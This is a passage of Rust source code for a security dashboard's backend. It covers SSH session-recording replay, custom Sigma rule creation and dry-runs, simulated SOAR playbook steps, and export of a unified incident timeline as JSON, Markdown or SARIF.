use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use axum::{
    extract::{Path as AxumPath, Query, State},
    http::{header, HeaderValue, StatusCode},
    response::{IntoResponse, Response},
    Json,
};
use chrono::{DateTime, Duration as ChronoDuration, Utc};
use serde::Deserialize;
use serde_json::{json, Value};
use sqlx::SqlitePool;
use uuid::Uuid;

use panelku_auth::AuthUser;
use panelku_core::{response::ok, AppError};

use crate::router::SecurityCtx;

// ─────────────────────────────────────────────────────────────────────────────
// Pure Helpers (unit-tested, no regex crate / ReDoS-safe)
// ─────────────────────────────────────────────────────────────────────────────

/// Case-insensitive wildcard matcher supporting `*` (any sequence).
fn wildcard_matches(haystack: &str, pattern: &str) -> bool {
    let h = haystack.to_ascii_lowercase();
    let p = pattern.trim().to_ascii_lowercase();
    if p.is_empty() {
        return false;
    }
    let parts: Vec<&str> = p.split('*').collect();
    if parts.len() == 1 {
        return h.contains(parts[0]);
    }
    let mut pos = 0usize;
    for (idx, part) in parts.iter().enumerate() {
        if part.is_empty() {
            continue;
        }
        if let Some(found) = h[pos..].find(part) {
            if idx == 0 && !p.starts_with('*') && found != 0 {
                return false;
            }
            pos += found + part.len();
        } else {
            return false;
        }
    }
    if !p.ends_with('*') {
        if let Some(last) = parts.last().filter(|s| !s.is_empty()) {
            return h.ends_with(last);
        }
    }
    true
}

pub fn matches_sigma_rule(text: &str, keywords: &[String], pattern: &str, match_mode: &str) -> bool {
    let low = text.to_ascii_lowercase();
    let clean_kw: Vec<String> = keywords
        .iter()
        .map(|k| k.trim().to_ascii_lowercase())
        .filter(|k| !k.is_empty())
        .collect();
    let pat = pattern.trim();

    if clean_kw.is_empty() && pat.is_empty() {
        return false;
    }

    let pat_match = if pat.is_empty() {
        None
    } else {
        Some(wildcard_matches(&low, pat))
    };

    if match_mode.eq_ignore_ascii_case("all") {
        let kw_ok = clean_kw.iter().all(|k| low.contains(k));
        kw_ok && pat_match.unwrap_or(true)
    } else {
        let kw_any = clean_kw.iter().any(|k| low.contains(k));
        kw_any || pat_match.unwrap_or(false)
    }
}

pub fn render_sigma_yaml(
    title: &str,
    description: &str,
    severity: &str,
    log_source: &str,
    match_mode: &str,
    keywords: &[String],
    pattern: &str,
    mitre_tactic: &str,
    mitre_technique: &str,
) -> String {
    let mut y = String::new();
    y.push_str(&format!("title: {}\n", title.replace('\n', " ")));
    y.push_str("status: experimental\n");
    if !description.trim().is_empty() {
        y.push_str(&format!("description: {}\n", description.replace('\n', " ")));
    }
    y.push_str(&format!("level: {}\n", severity.to_ascii_lowercase()));
    y.push_str("logsource:\n");
    y.push_str("  product: linux\n");
    y.push_str(&format!("  service: {log_source}\n"));
    y.push_str("detection:\n");
    if !keywords.is_empty() {
        y.push_str("  keywords:\n");
        for k in keywords {
            let trimmed = k.trim();
            if !trimmed.is_empty() {
                y.push_str(&format!("    - \"{}\"\n", trimmed.replace('"', "\\\"")));
            }
        }
    }
    if !pattern.trim().is_empty() {
        y.push_str(&format!(
            "  pattern: \"{}\"\n",
            pattern.trim().replace('"', "\\\"")
        ));
    }
    let cond = if match_mode.eq_ignore_ascii_case("all") {
        match (!keywords.is_empty(), !pattern.trim().is_empty()) {
            (true, true) => "all of keywords and pattern",
            (true, false) => "all of keywords",
            _ => "pattern",
        }
    } else {
        match (!keywords.is_empty(), !pattern.trim().is_empty()) {
            (true, true) => "1 of keywords or pattern",
            (true, false) => "1 of keywords",
            _ => "pattern",
        }
    };
    y.push_str(&format!("  condition: {cond}\n"));
    if !mitre_tactic.trim().is_empty() || !mitre_technique.trim().is_empty() {
        y.push_str("tags:\n");
        if !mitre_tactic.trim().is_empty() {
            y.push_str(&format!(
                "  - attack.{}\n",
                mitre_tactic.trim().to_ascii_lowercase().replace(' ', "_")
            ));
        }
        if !mitre_technique.trim().is_empty() {
            y.push_str(&format!(
                "  - attack.{}\n",
                mitre_technique.trim().to_ascii_lowercase()
            ));
        }
    }
    y
}

pub fn parse_asciinema_cast(raw: &str) -> (Value, Vec<Value>) {
    let mut lines = raw.lines();
    let header: Value = lines
        .next()
        .and_then(|l| serde_json::from_str(l).ok())
        .unwrap_or_else(|| json!({ "version": 2, "width": 80, "height": 24 }));

    let mut frames = Vec::new();
    for line in lines {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        if let Ok(arr) = serde_json::from_str::<Value>(trimmed) {
            if arr.is_array() && arr.as_array().is_some_and(|a| a.len() >= 3) {
                frames.push(arr);
            }
        }
    }
    (header, frames)
}

fn ensure_within_recordings_dir(storage_dir: &Path, candidate: &Path) -> Result<PathBuf, AppError> {
    let base = storage_dir.join("recordings");
    let canon_base = std::fs::canonicalize(&base).unwrap_or(base);
    let canon_target = std::fs::canonicalize(candidate)
        .map_err(|_| AppError::NotFound("Recording file not found on disk".into()))?;
    if !canon_target.starts_with(&canon_base) {
        return Err(AppError::Forbidden("Invalid recording path".into()));
    }
    Ok(canon_target)
}

pub fn build_sarif_report(items: &[Value]) -> Value {
    let mut rules_map: BTreeMap<String, Value> = BTreeMap::new();
    let mut results = Vec::with_capacity(items.len());

    for item in items {
        let source = item["source"].as_str().unwrap_or("panelku");
        let rule_id = item["ruleId"]
            .as_str()
            .filter(|s| !s.is_empty())
            .unwrap_or(source)
            .to_string();
        let sev = item["severity"].as_str().unwrap_or("medium").to_ascii_lowercase();
        let sarif_level = match sev.as_str() {
            "critical" | "high" | "error" => "error",
            "medium" | "warning" => "warning",
            _ => "note",
        };
        let title = item["title"].as_str().unwrap_or("Security Event");
        let detail = item["detail"].as_str().unwrap_or("");
        let ts = item["timestamp"].as_str().unwrap_or("");
        let src_ip = item["srcIp"].as_str().unwrap_or("host");

        rules_map.entry(rule_id.clone()).or_insert_with(|| {
            json!({
                "id": rule_id,
                "name": title,
                "shortDescription": { "text": title },
                "defaultConfiguration": { "level": sarif_level }
            })
        });

        results.push(json!({
            "ruleId": rule_id,
            "level": sarif_level,
            "message": { "text": format!("[{source}] {title} — {detail} (src: {src_ip})") },
            "properties": {
                "timestamp": ts,
                "source": source,
                "severity": sev,
                "srcIp": src_ip
            }
        }));
    }

    let rules: Vec<Value> = rules_map.into_values().collect();
    json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "PanelKu SOC & XDR",
                    "version": env!("CARGO_PKG_VERSION"),
                    "rules": rules
                }
            },
            "results": results
        }]
    })
}

pub fn build_markdown_report(items: &[Value], hours: i64) -> String {
    let mut out = String::new();
    out.push_str("# PanelKu Unified Incident Correlation Timeline\n\n");
    out.push_str(&format!(
        "- Generated: {}\n- Window: Last {} hour(s)\n- Total Events: {}\n\n",
        Utc::now().to_rfc3339(),
        hours,
        items.len()
    ));
    out.push_str("| Timestamp | Source | Severity | Src IP | Title | Detail |\n");
    out.push_str("| :--- | :--- | :--- | :--- | :--- | :--- |\n");
    for item in items {
        let esc = |s: &str| s.replace('|', "\\|").replace('\n', " ");
        out.push_str(&format!(
            "| {} | {} | {} | {} | {} | {} |\n",
            esc(item["timestamp"].as_str().unwrap_or("")),
            esc(item["source"].as_str().unwrap_or("")),
            esc(item["severity"].as_str().unwrap_or("")),
            esc(item["srcIp"].as_str().unwrap_or("host")),
            esc(item["title"].as_str().unwrap_or("")),
            esc(item["detail"].as_str().unwrap_or("")),
        ));
    }
    out
}

// ─────────────────────────────────────────────────────────────────────────────
// 1. SSH Bastion / Web PTY Session Replay Endpoints
// ─────────────────────────────────────────────────────────────────────────────

#[derive(Deserialize)]
pub struct RecordingsQuery {
    pub q: Option<String>,
}

pub async fn list_recordings(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Query(query): Query<RecordingsQuery>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")
        .or_else(|_| user.require_permission("terminal", "execute"))?;

    let rows: Vec<(String, String, String, String, i64, i64, String, i64, i64, String, Option<String>)> =
        sqlx::query_as(
            "SELECT id, user_id, username, session_type, cols, rows, command_index, duration_ms, event_count, started_at, ended_at
             FROM bastion_sessions
             ORDER BY started_at DESC
             LIMIT 100",
        )
        .fetch_all(&ctx.db)
        .await
        .unwrap_or_default();

    let needle = query.q.unwrap_or_default().trim().to_ascii_lowercase();
    let sessions: Vec<Value> = rows
        .into_iter()
        .filter(|(_, _, username, _, _, _, cmd_idx, _, _, _, _)| {
            needle.is_empty()
                || username.to_ascii_lowercase().contains(&needle)
                || cmd_idx.to_ascii_lowercase().contains(&needle)
        })
        .map(|(id, user_id, username, session_type, cols, rows_n, cmd_idx, duration_ms, event_count, started_at, ended_at)| {
            let cmds: Value = serde_json::from_str(&cmd_idx).unwrap_or_else(|_| json!([]));
            json!({
                "id": id,
                "userId": user_id,
                "username": username,
                "sessionType": session_type,
                "cols": cols,
                "rows": rows_n,
                "commands": cmds,
                "commandCount": cmds.as_array().map(|a| a.len()).unwrap_or(0),
                "durationMs": duration_ms,
                "eventCount": event_count,
                "startedAt": started_at,
                "endedAt": ended_at,
            })
        })
        .collect();

    Ok(ok(json!({ "sessions": sessions }), "Session recordings loaded"))
}

pub async fn get_recording_cast(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    AxumPath(id): AxumPath<String>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")
        .or_else(|_| user.require_permission("terminal", "execute"))?;

    let row: Option<(String, String, String, i64, i64, String, String, i64, i64, String, Option<String>)> =
        sqlx::query_as(
            "SELECT id, username, session_type, cols, rows, cast_path, command_index, duration_ms, event_count, started_at, ended_at
             FROM bastion_sessions WHERE id = ?1",
        )
        .bind(&id)
        .fetch_optional(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;

    let Some((sid, username, session_type, cols, rows_n, cast_path, cmd_idx, duration_ms, event_count, started_at, ended_at)) = row else {
        return Err(AppError::NotFound("Recording not found".into()));
    };

    let safe_path = ensure_within_recordings_dir(&ctx.storage_dir, Path::new(&cast_path))?;
    let raw = tokio::fs::read_to_string(&safe_path)
        .await
        .map_err(|e| AppError::Internal(format!("Failed reading cast file: {e}")))?;

    let (header, frames) = parse_asciinema_cast(&raw);
    let commands: Value = serde_json::from_str(&cmd_idx).unwrap_or_else(|_| json!([]));

    Ok(ok(
        json!({
            "session": {
                "id": sid,
                "username": username,
                "sessionType": session_type,
                "cols": cols,
                "rows": rows_n,
                "durationMs": duration_ms,
                "eventCount": event_count,
                "startedAt": started_at,
                "endedAt": ended_at,
            },
            "header": header,
            "frames": frames,
            "commands": commands,
        }),
        "Recording cast loaded",
    ))
}

pub async fn delete_recording(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    AxumPath(id): AxumPath<String>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "manage")?;

    let cast_path: Option<String> = sqlx::query_scalar("SELECT cast_path FROM bastion_sessions WHERE id = ?1")
        .bind(&id)
        .fetch_optional(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;

    let Some(path_str) = cast_path else {
        return Err(AppError::NotFound("Recording not found".into()));
    };

    if let Ok(safe_path) = ensure_within_recordings_dir(&ctx.storage_dir, Path::new(&path_str)) {
        let _ = tokio::fs::remove_file(safe_path).await;
    }

    sqlx::query("DELETE FROM bastion_sessions WHERE id = ?1")
        .bind(&id)
        .execute(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;

    Ok(ok(json!({ "id": id, "deleted": true }), "Recording deleted"))
}

// ─────────────────────────────────────────────────────────────────────────────
// 2. Visual Custom Sigma Rules & Dry-Run Engine
// ─────────────────────────────────────────────────────────────────────────────

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CustomSigmaBody {
    pub title: String,
    pub description: Option<String>,
    pub severity: Option<String>,
    pub log_source: Option<String>,
    pub match_mode: Option<String>,
    pub keywords: Option<Vec<String>>,
    pub pattern: Option<String>,
    pub mitre_tactic: Option<String>,
    pub mitre_technique: Option<String>,
}

pub async fn list_custom_sigma_rules(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let rows: Vec<(String, String, String, String, String, String, String, String, String, String, i64, i64, Option<String>, String, String)> =
        sqlx::query_as(
            "SELECT id, title, description, severity, log_source, match_mode, keywords_json, pattern, mitre_tactic, mitre_technique, enabled, hit_count, last_hit_at, created_by, created_at
             FROM custom_sigma_rules ORDER BY created_at DESC",
        )
        .fetch_all(&ctx.db)
        .await
        .unwrap_or_default();

    let rules: Vec<Value> = rows
        .into_iter()
        .map(|(id, title, desc, sev, log_src, mode, kw_json, pat, tactic, tech, enabled, hits, last_hit, by, created)| {
            let kws: Vec<String> = serde_json::from_str(&kw_json).unwrap_or_default();
            let yaml = render_sigma_yaml(&title, &desc, &sev, &log_src, &mode, &kws, &pat, &tactic, &tech);
            json!({
                "id": id,
                "title": title,
                "description": desc,
                "severity": sev,
                "logSource": log_src,
                "matchMode": mode,
                "keywords": kws,
                "pattern": pat,
                "mitreTactic": tactic,
                "mitreTechnique": tech,
                "enabled": enabled != 0,
                "hitCount": hits,
                "lastHitAt": last_hit,
                "createdBy": by,
                "createdAt": created,
                "yaml": yaml,
            })
        })
        .collect();

    Ok(ok(json!({ "rules": rules }), "Custom Sigma rules loaded"))
}

pub async fn create_custom_sigma_rule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Json(body): Json<CustomSigmaBody>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "manage")?;
    let title = body.title.trim();
    if title.is_empty() {
        return Err(AppError::BadRequest("Rule title is required".into()));
    }
    let keywords: Vec<String> = body
        .keywords
        .unwrap_or_default()
        .into_iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect();
    let pattern = body.pattern.unwrap_or_default().trim().to_string();
    if keywords.is_empty() && pattern.is_empty() {
        return Err(AppError::BadRequest("Provide at least one keyword or wildcard pattern".into()));
    }
    let severity = match body.severity.as_deref().unwrap_or("medium").to_ascii_lowercase().as_str() {
        "critical" => "critical",
        "high" => "high",
        "low" => "low",
        _ => "medium",
    };
    let log_source = match body.log_source.as_deref().unwrap_or("all").to_ascii_lowercase().as_str() {
        "xdr" => "xdr",
        "audit" => "audit",
        "fim" => "fim",
        _ => "all",
    };
    let match_mode = if body.match_mode.as_deref().is_some_and(|m| m.eq_ignore_ascii_case("all")) {
        "all"
    } else {
        "any"
    };
    let desc = body.description.unwrap_or_default().trim().to_string();
    let tactic = body.mitre_tactic.unwrap_or_default().trim().to_string();
    let tech = body.mitre_technique.unwrap_or_default().trim().to_string();
    let id = Uuid::new_v4().to_string();
    let now = Utc::now().to_rfc3339();
    let kw_json = serde_json::to_string(&keywords).unwrap_or_else(|_| "[]".into());

    sqlx::query(
        "INSERT INTO custom_sigma_rules
         (id, title, description, severity, log_source, match_mode, keywords_json, pattern, mitre_tactic, mitre_technique, enabled, hit_count, created_by, created_at)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, 1, 0, ?11, ?12)",
    )
    .bind(&id)
    .bind(title)
    .bind(&desc)
    .bind(severity)
    .bind(log_source)
    .bind(match_mode)
    .bind(&kw_json)
    .bind(&pattern)
    .bind(&tactic)
    .bind(&tech)
    .bind(&user.username)
    .bind(&now)
    .execute(&ctx.db)
    .await
    .map_err(|e| AppError::Internal(e.to_string()))?;

    let yaml = render_sigma_yaml(title, &desc, severity, log_source, match_mode, &keywords, &pattern, &tactic, &tech);
    Ok(ok(json!({ "id": id, "yaml": yaml }), "Custom Sigma rule created"))
}

pub async fn delete_custom_sigma_rule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    AxumPath(id): AxumPath<String>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "manage")?;
    sqlx::query("DELETE FROM custom_sigma_rules WHERE id = ?1")
        .bind(&id)
        .execute(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;
    Ok(ok(json!({ "id": id, "deleted": true }), "Custom Sigma rule deleted"))
}

pub async fn toggle_custom_sigma_rule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    AxumPath(id): AxumPath<String>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "manage")?;
    sqlx::query("UPDATE custom_sigma_rules SET enabled = CASE WHEN enabled = 1 THEN 0 ELSE 1 END WHERE id = ?1")
        .bind(&id)
        .execute(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;
    let enabled: i64 = sqlx::query_scalar("SELECT enabled FROM custom_sigma_rules WHERE id = ?1")
        .bind(&id)
        .fetch_optional(&ctx.db)
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?
        .unwrap_or(0);
    Ok(ok(json!({ "id": id, "enabled": enabled != 0 }), "Custom Sigma rule toggled"))
}

pub async fn dry_run_sigma_rule(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Json(body): Json<CustomSigmaBody>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let keywords: Vec<String> = body
        .keywords
        .unwrap_or_default()
        .into_iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect();
    let pattern = body.pattern.unwrap_or_default().trim().to_string();
    let match_mode = body.match_mode.as_deref().unwrap_or("any");
    let log_source = body.log_source.as_deref().unwrap_or("all").to_ascii_lowercase();
    let severity = body.severity.as_deref().unwrap_or("medium");
    let title = if body.title.trim().is_empty() { "Untitled Rule" } else { body.title.trim() };

    let mut samples: Vec<(String, String, String, String)> = Vec::new();
    if log_source == "all" || log_source == "xdr" {
        let rows: Vec<(String, String, String, String)> = sqlx::query_as(
            "SELECT source, created_at, COALESCE(src_ip, 'host'), summary || ' ' || raw_log
             FROM xdr_events ORDER BY created_at DESC LIMIT 250",
        )
        .fetch_all(&ctx.db)
        .await
        .unwrap_or_default();
        samples.extend(rows);
    }
    if log_source == "all" || log_source == "audit" {
        let rows: Vec<(String, String, String, String)> = sqlx::query_as(
            "SELECT 'audit', created_at, COALESCE(ip, 'host'), action || ' ' || COALESCE(resource, '') || ' ' || COALESCE(details, '')
             FROM audit_logs ORDER BY created_at DESC LIMIT 150",
        )
        .fetch_all(&ctx.db)
        .await
        .unwrap_or_default();
        samples.extend(rows);
    }

    let scanned = samples.len();
    let mut matches = Vec::new();
    let mut matched_count = 0usize;
    for (src, ts, ip, text) in samples {
        if matches_sigma_rule(&text, &keywords, &pattern, match_mode) {
            matched_count += 1;
            if matches.len() < 50 {
                let preview: String = text.chars().take(220).collect();
                matches.push(json!({
                    "source": src,
                    "timestamp": ts,
                    "srcIp": ip,
                    "preview": preview,
                }));
            }
        }
    }

    let yaml = render_sigma_yaml(
        title,
        body.description.as_deref().unwrap_or(""),
        severity,
        &log_source,
        match_mode,
        &keywords,
        &pattern,
        body.mitre_tactic.as_deref().unwrap_or(""),
        body.mitre_technique.as_deref().unwrap_or(""),
    );

    Ok(ok(
        json!({
            "scanned": scanned,
            "matchedCount": matched_count,
            "matches": matches,
            "generatedYaml": yaml,
        }),
        "Sigma dry-run completed",
    ))
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SoarDryRunBody {
    pub name: Option<String>,
    pub trigger_type: String,
    pub condition_field: Option<String>,
    pub condition_value: Option<String>,
    pub actions: Vec<String>,
    pub sample_ip: Option<String>,
}

pub async fn dry_run_soar_playbook(
    user: AuthUser,
    Json(body): Json<SoarDryRunBody>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let sample_ip = body
        .sample_ip
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("203.0.113.42");
    let cond_field = body.condition_field.as_deref().unwrap_or("severity");
    let cond_val = body.condition_value.as_deref().unwrap_or("critical");

    let steps: Vec<Value> = body
        .actions
        .iter()
        .enumerate()
        .map(|(idx, action)| {
            let detail = match action.as_str() {
                "block_ip_nftables" => format!("Would insert {sample_ip} into gateway_blocked_ips (24h) and sync nftables."),
                "fleet_mesh_ban" => format!("Would propagate fleet-wide ban for {sample_ip} to connected cluster nodes."),
                "enable_under_attack" => "Would enable Under-Attack Shield challenge mode on edge gateway.".to_string(),
                "create_case" => format!("Would open a new SOAR incident case linked to trigger '{}'.", body.trigger_type),
                "notify_all" => "Would dispatch alert notification to Telegram/WhatsApp/Webhook sinks.".to_string(),
                "quarantine_container" => "Would pause/stop offending Docker container (simulated).".to_string(),
                other => format!("Custom action '{other}' would be executed."),
            };
            json!({
                "step": idx + 1,
                "action": action,
                "wouldExecute": true,
                "detail": detail,
            })
        })
        .collect();

    Ok(ok(
        json!({
            "playbookName": body.name.as_deref().unwrap_or("Untitled Playbook"),
            "triggerType": body.trigger_type,
            "conditionSummary": format!("{cond_field} == {cond_val}"),
            "sampleIp": sample_ip,
            "steps": steps,
            "simulatedOnly": true,
        }),
        "SOAR dry-run simulation complete",
    ))
}

// ─────────────────────────────────────────────────────────────────────────────
// 3. Unified Incident Correlation Timeline & Export
// ─────────────────────────────────────────────────────────────────────────────

#[derive(Deserialize)]
pub struct TimelineQuery {
    pub ip: Option<String>,
    pub source: Option<String>,
    pub severity: Option<String>,
    pub hours: Option<i64>,
    pub format: Option<String>,
}

async fn collect_timeline_events(
    db: &SqlitePool,
    ip_filter: &str,
    source_filter: &str,
    severity_filter: &str,
    hours: i64,
) -> Vec<Value> {
    let cutoff = (Utc::now() - ChronoDuration::hours(hours.clamp(1, 24 * 90))).to_rfc3339();
    let mut items: Vec<Value> = Vec::new();

    // XDR Alerts
    let xdr_rows: Vec<(String, String, String, String, Option<String>, String, String, String)> = sqlx::query_as(
        "SELECT id, rule_id, title, severity, src_ip, status, COALESCE(mitre_technique, ''), created_at
         FROM xdr_alerts WHERE created_at >= ?1 ORDER BY created_at DESC LIMIT 80",
    )
    .bind(&cutoff)
    .fetch_all(db)
    .await
    .unwrap_or_default();
    for (id, rule_id, title, sev, src_ip, status, mitre, ts) in xdr_rows {
        items.push(json!({
            "id": id,
            "source": "xdr",
            "ruleId": rule_id,
            "title": title,
            "severity": sev.to_ascii_lowercase(),
            "srcIp": src_ip.unwrap_or_else(|| "host".into()),
            "detail": format!("status={status}{}", if mitre.is_empty() { String::new() } else { format!(" · {mitre}") }),
            "timestamp": ts,
        }));
    }

    // WAF Honeypot Hits
    let waf_rows: Vec<(String, String, String, Option<String>, String)> = sqlx::query_as(
        "SELECT id, ip, path, user_agent, created_at
         FROM honeypot_hits WHERE created_at >= ?1 ORDER BY created_at DESC LIMIT 60",
    )
    .bind(&cutoff)
    .fetch_all(db)
    .await
    .unwrap_or_default();
    for (id, ip, path, ua, ts) in waf_rows {
        items.push(json!({
            "id": id,
            "source": "waf",
            "ruleId": "WAF-HONEYPOT",
            "title": format!("Honeypot Trap Hit: {path}"),
            "severity": "high",
            "srcIp": ip,
            "detail": ua.unwrap_or_default(),
            "timestamp": ts,
        }));
    }

    // EDR Ransomware Incidents
    let edr_rows: Vec<(String, String, String, String, Option<String>, String)> = sqlx::query_as(
        "SELECT id, incident_type, severity, target_path, action_taken, created_at
         FROM edr_incidents WHERE created_at >= ?1 ORDER BY created_at DESC LIMIT 50",
    )
    .bind(&cutoff)
    .fetch_all(db)
    .await
    .unwrap_or_default();
    for (id, inc_type, sev, target, action, ts) in edr_rows {
        items.push(json!({
            "id": id,
            "source": "edr",
            "ruleId": format!("EDR-{inc_type}"),
            "title": format!("EDR Incident: {inc_type}"),
            "severity": sev.to_ascii_lowercase(),
            "srcIp": "host",
            "detail": format!("{target} ({})", action.unwrap_or_else(|| "detected".into())),
            "timestamp": ts,
        }));
    }

    // Fleet Mesh Bans
    let mesh_rows: Vec<(String, String, String, Option<String>, String, String)> = sqlx::query_as(
        "SELECT id, ip, cidr, reason, origin_node, created_at
         FROM fleet_mesh_bans WHERE created_at >= ?1 ORDER BY created_at DESC LIMIT 40",
    )
    .bind(&cutoff)
    .fetch_all(db)
    .await
    .unwrap_or_default();
    for (id, ip, cidr, reason, origin, ts) in mesh_rows {
        let target = if ip.is_empty() { cidr } else { ip };
        items.push(json!({
            "id": id,
            "source": "fleet",
            "ruleId": "FLEET-BAN",
            "title": format!("Fleet Mesh Ban ({origin})"),
            "severity": "medium",
            "srcIp": target,
            "detail": reason.unwrap_or_default(),
            "timestamp": ts,
        }));
    }

    // Audit Logs
    let audit_rows: Vec<(String, String, Option<String>, Option<String>, Option<String>, String)> = sqlx::query_as(
        "SELECT id, action, username, ip, resource, created_at
         FROM audit_logs WHERE created_at >= ?1 ORDER BY created_at DESC LIMIT 60",
    )
    .bind(&cutoff)
    .fetch_all(db)
    .await
    .unwrap_or_default();
    for (id, action, uname, ip, resource, ts) in audit_rows {
        items.push(json!({
            "id": id,
            "source": "audit",
            "ruleId": "AUDIT",
            "title": format!("Audit: {action}"),
            "severity": "low",
            "srcIp": ip.unwrap_or_else(|| "host".into()),
            "detail": format!("{} {}", uname.unwrap_or_default(), resource.unwrap_or_default()).trim().to_string(),
            "timestamp": ts,
        }));
    }

    let ip_q = ip_filter.trim().to_ascii_lowercase();
    let src_q = source_filter.trim().to_ascii_lowercase();
    let sev_q = severity_filter.trim().to_ascii_lowercase();

    items.retain(|it| {
        if !src_q.is_empty() && src_q != "all" && it["source"].as_str().unwrap_or("") != src_q {
            return false;
        }
        if !sev_q.is_empty() && sev_q != "all" && it["severity"].as_str().unwrap_or("") != sev_q {
            return false;
        }
        if !ip_q.is_empty() {
            let ip_s = it["srcIp"].as_str().unwrap_or("").to_ascii_lowercase();
            let det_s = it["detail"].as_str().unwrap_or("").to_ascii_lowercase();
            if !ip_s.contains(&ip_q) && !det_s.contains(&ip_q) {
                return false;
            }
        }
        true
    });

    items.sort_by(|a, b| {
        let ta = a["timestamp"].as_str().and_then(|s| DateTime::parse_from_rfc3339(s).ok());
        let tb = b["timestamp"].as_str().and_then(|s| DateTime::parse_from_rfc3339(s).ok());
        match (tb, ta) {
            (Some(db), Some(da)) => db.cmp(&da),
            _ => b["timestamp"].as_str().unwrap_or("").cmp(a["timestamp"].as_str().unwrap_or("")),
        }
    });
    items.truncate(200);
    items
}

pub async fn unified_timeline(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Query(query): Query<TimelineQuery>,
) -> Result<impl IntoResponse, AppError> {
    user.require_permission("security", "read")?;
    let hours = query.hours.unwrap_or(72).clamp(1, 24 * 90);
    let items = collect_timeline_events(
        &ctx.db,
        query.ip.as_deref().unwrap_or(""),
        query.source.as_deref().unwrap_or("all"),
        query.severity.as_deref().unwrap_or("all"),
        hours,
    )
    .await;

    let mut summary: BTreeMap<String, usize> = BTreeMap::new();
    for it in &items {
        let src = it["source"].as_str().unwrap_or("other").to_string();
        *summary.entry(src).or_insert(0) += 1;
    }

    Ok(ok(
        json!({
            "total": items.len(),
            "hours": hours,
            "summaryBySource": summary,
            "items": items,
        }),
        "Unified incident timeline loaded",
    ))
}

pub async fn export_timeline(
    State(ctx): State<SecurityCtx>,
    user: AuthUser,
    Query(query): Query<TimelineQuery>,
) -> Result<Response, AppError> {
    user.require_permission("security", "read")?;
    let hours = query.hours.unwrap_or(72).clamp(1, 24 * 90);
    let items = collect_timeline_events(
        &ctx.db,
        query.ip.as_deref().unwrap_or(""),
        query.source.as_deref().unwrap_or("all"),
        query.severity.as_deref().unwrap_or("all"),
        hours,
    )
    .await;

    let fmt = query.format.unwrap_or_else(|| "json".into()).to_ascii_lowercase();
    let (content_type, filename, body) = match fmt.as_str() {
        "markdown" | "md" => (
            "text/markdown; charset=utf-8",
            "panelku-incident-timeline.md",
            build_markdown_report(&items, hours),
        ),
        "sarif" => (
            "application/sarif+json; charset=utf-8",
            "panelku-incident-timeline.sarif",
            serde_json::to_string_pretty(&build_sarif_report(&items)).unwrap_or_else(|_| "{}".into()),
        ),
        _ => (
            "application/json; charset=utf-8",
            "panelku-incident-timeline.json",
            serde_json::to_string_pretty(&json!({
                "generatedAt": Utc::now().to_rfc3339(),
                "hours": hours,
                "total": items.len(),
                "items": items,
            }))
            .unwrap_or_else(|_| "{}".into()),
        ),
    };

    let mut res = (StatusCode::OK, body).into_response();
    if let Ok(ct) = HeaderValue::from_str(content_type) {
        res.headers_mut().insert(header::CONTENT_TYPE, ct);
    }
    if let Ok(cd) = HeaderValue::from_str(&format!("attachment; filename=\"{filename}\"")) {
        res.headers_mut().insert(header::CONTENT_DISPOSITION, cd);
    }
    Ok(res)
}

// ─────────────────────────────────────────────────────────────────────────────
// 4. Scheduled Executive & Compliance Reports (Fase 5)
// ─────────────────────────────────────────────────────────────────────────────

pub async fn build_executive_compliance_report(
    db: &SqlitePool,
    lang: &str,
    format: &str,
) -> String {
    let open_alerts: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM xdr_alerts WHERE status = 'open'")
        .fetch_one(db)
        .await
        .unwrap_or(0);
    let crit_alerts: i64 = sqlx::query_scalar(
        "SELECT COUNT(*) FROM xdr_alerts WHERE status = 'open' AND severity = 'critical'",
    )
    .fetch_one(db)
    .await
    .unwrap_or(0);
    let blocked_ips: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM gateway_blocked_ips")
        .fetch_one(db)
        .await
        .unwrap_or(0);
    let custom_sigma: i64 =
        sqlx::query_scalar("SELECT COUNT(*) FROM custom_sigma_rules WHERE enabled = 1")
            .fetch_one(db)
            .await
            .unwrap_or(0);
    let recordings: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM bastion_sessions")
        .fetch_one(db)
        .await
        .unwrap_or(0);
    let timeline = collect_timeline_events(db, "", "all", "all", 168).await;
    let is_id = lang.eq_ignore_ascii_case("id") || lang.eq_ignore_ascii_case("in");
